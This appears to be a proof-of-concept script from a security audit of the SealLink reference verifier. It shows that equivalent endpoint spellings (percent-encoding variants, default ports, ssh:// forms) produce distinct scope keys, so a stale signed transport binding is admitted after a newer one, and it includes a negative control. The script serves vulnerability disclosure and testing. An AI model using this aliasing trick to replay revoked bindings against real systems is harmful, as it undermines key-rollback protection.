#!/usr/bin/env python3
"""
PoC for H-04 [Class I — MEDIUM]: canonicalize_endpoint() Underspecification &
Incomplete Normalization Enables transport-binding statement-head Rollback Bypass
on unmodified SealLink v1.0.0-draft.27 (bff37882).

Citations:
  - spec/SPEC-03-identity-and-custody.md §3.1 (L95)
  - tools/seallink_verifier.py _TRANSPORT_DEFAULT_PORTS (L362-368), _canonicalize_transport_endpoint (L505-536)
"""

from __future__ import annotations

import seallink_ref as sl
import seallink_verifier as sv

NOW = 1_770_000_000
TIP = 750_000


def _bh(h: int) -> str:
    return sl.sha256(f"h04-blk-{h}".encode("utf-8")).hex()


def main() -> None:
    assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema must be enabled"
    v = sv.Tier1Verifier(require_jsonschema=True)
    net, genesis = v.pinned_network, v.pinned_genesis

    blks = {_bh(h): h for h in range(TIP - 3000, TIP + 1)}
    btimes = {str(h): (NOW - 300) - (TIP - h) * 600 for h in range(TIP - 3000, TIP + 1)}

    owner_sk = sl.deterministic_privkey("poc-h04-owner")
    owner_pol = {"kind": "key", "pk": sl.compressed_pubkey(owner_sk)}
    grant_sk = sl.deterministic_privkey("poc-h04-grant")
    grant_pk = sl.xonly_pubkey(grant_sk)
    reg = {"txid": sl.sha256(b"poc-h04-reg").hex(), "vout": 0}
    iss_pin = {"name": "id/alice", "registration": reg, "owner_policy": owner_pol}

    nrec = sv.make_name_history("id/alice", reg, owner_pol, {"link": {"grant": grant_pk}}, first_height=748000, update_height=749000)
    for u in nrec["updates"]:
        uh = u["confirmed_height"]
        u["block_hash"] = _bh(uh)
        u["block_time"] = btimes[str(uh)]

    chain = sv.ChainView(
        {
            "network": net,
            "genesis": genesis,
            "tip_height": TIP,
            "tip_hash": _bh(TIP),
            "tip_header_time": NOW - 60,
            "tip_first_sight": NOW - 30,
            "now": NOW,
            "clock_watermark": NOW - 100,
            "tip_median_time_past": NOW - 300,
            "credible_utc_interval": [NOW - 10, NOW + 10],
            "best_header_height": TIP,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "observation_bracket": {
                "consistent": True,
                "start": {"height": TIP, "hash": _bh(TIP)},
                "end": {"height": TIP, "hash": _bh(TIP)},
            },
            "comparison_peers": [
                {"id": "p1", "height": TIP, "hash_at_tip": _bh(TIP), "healthy": True},
                {"id": "p2", "height": TIP, "hash_at_tip": _bh(TIP), "healthy": True},
            ],
            "blocks": blks,
            "block_times": btimes,
            "names": {"id/alice": nrec},
            "txs": {},
            "utxos": {},
            "manifests": {},
        }
    )

    def make_tb(seq: int, transport: str, endpoint: str, key_alg: str, key_hex: str) -> dict:
        p = {
            "type": "seallink-statement/1",
            "network": net,
            "genesis": genesis,
            "issuer": iss_pin,
            "statement_kind": "transport-binding",
            "subject": {"transport": transport, "endpoint": endpoint, "key_alg": key_alg, "key_hex": key_hex},
            "seq": seq,
            "not_before": NOW - 3600,
            "not_after": NOW + 3600,
        }
        return {
            "payload": p,
            "signatures": {
                "policy": {"m": 1, "pks": [grant_pk]},
                "sigs": [{"pk": grant_pk, "sig": sl.schnorr_sign(sl.signing_digest(p), grant_sk)}],
            },
        }

    ed_pk = sl.ed25519_pubkey(sl.deterministic_ed25519_seed("poc-h04-ed"))
    spki_hex = sl.sha256(b"poc-h04-spki").hex()

    # --- Positive Exploit: Equivalent RFC 3986 / same-transport endpoints bypass MANIFEST_ROLLBACK ---
    alias_pairs = [
        ("https unreserved %61 vs a", "https-tls-spki", "https://example.com/api", "https://example.com/%61pi", "sha256-spki", spki_hex),
        ("https pct-hex %2A vs %2a", "https-tls-spki", "https://example.com/a%2Ab", "https://example.com/a%2ab", "sha256-spki", spki_hex),
        ("ssh:// vs host:22", "ssh", "ssh://example.com", "example.com:22", "ed25519", ed_pk),
        ("ssh host:22 vs bare host", "ssh", "example.com:22", "example.com", "ed25519", ed_pk),
        ("xmpp :5222 vs bare", "xmpp", "xmpp://example.com:5222", "xmpp://example.com", "ed25519", ed_pk),
    ]
    for idx, (label, tr, ep_hi, ep_lo, kalg, khex) in enumerate(alias_pairs, 1):
        j = sv.FencedJournal(f"{idx:02x}" * 32, chain_scope=(net, genesis))
        r_hi = v.verify_statement(make_tb(2, tr, ep_hi, kalg, khex), chain, journal=j, trust_root_pin=iss_pin)
        r_lo = v.verify_statement(make_tb(1, tr, ep_lo, kalg, khex), chain, journal=j, trust_root_pin=iss_pin)
        assert r_hi.verdict == "ADMIT", f"{label} seq=2 failed: {r_hi}"
        assert r_lo.verdict == "ADMIT", f"{label} expected rollback bypass ADMIT on seq=1, got {r_lo}"
        assert r_hi.details["subject_scope_key"] != r_lo.details["subject_scope_key"]
        print(f"PASS [positive-{idx}]: {label} produced distinct scope_keys; stale seq=1 replayed after seq=2 -> ADMIT")

    # --- Negative Control: Canonicalized HTTPS://example.com:443/ vs https://example.com triggers MANIFEST_ROLLBACK ---
    j_ctrl = sv.FencedJournal("ff" * 32, chain_scope=(net, genesis))
    rc_hi = v.verify_statement(make_tb(2, "https-tls-spki", "HTTPS://example.com:443/", "sha256-spki", spki_hex), chain, journal=j_ctrl, trust_root_pin=iss_pin)
    rc_lo = v.verify_statement(make_tb(1, "https-tls-spki", "https://example.com", "sha256-spki", spki_hex), chain, journal=j_ctrl, trust_root_pin=iss_pin)
    assert rc_hi.verdict == "ADMIT"
    assert rc_lo.verdict == "REFUSE" and rc_lo.refusal_code == "MANIFEST_ROLLBACK"
    print("PASS [negative-control]: HTTPS://example.com:443/ (seq=2) -> https://example.com (seq=1) shares scope_key and refuses MANIFEST_ROLLBACK")


if __name__ == "__main__":
    main()
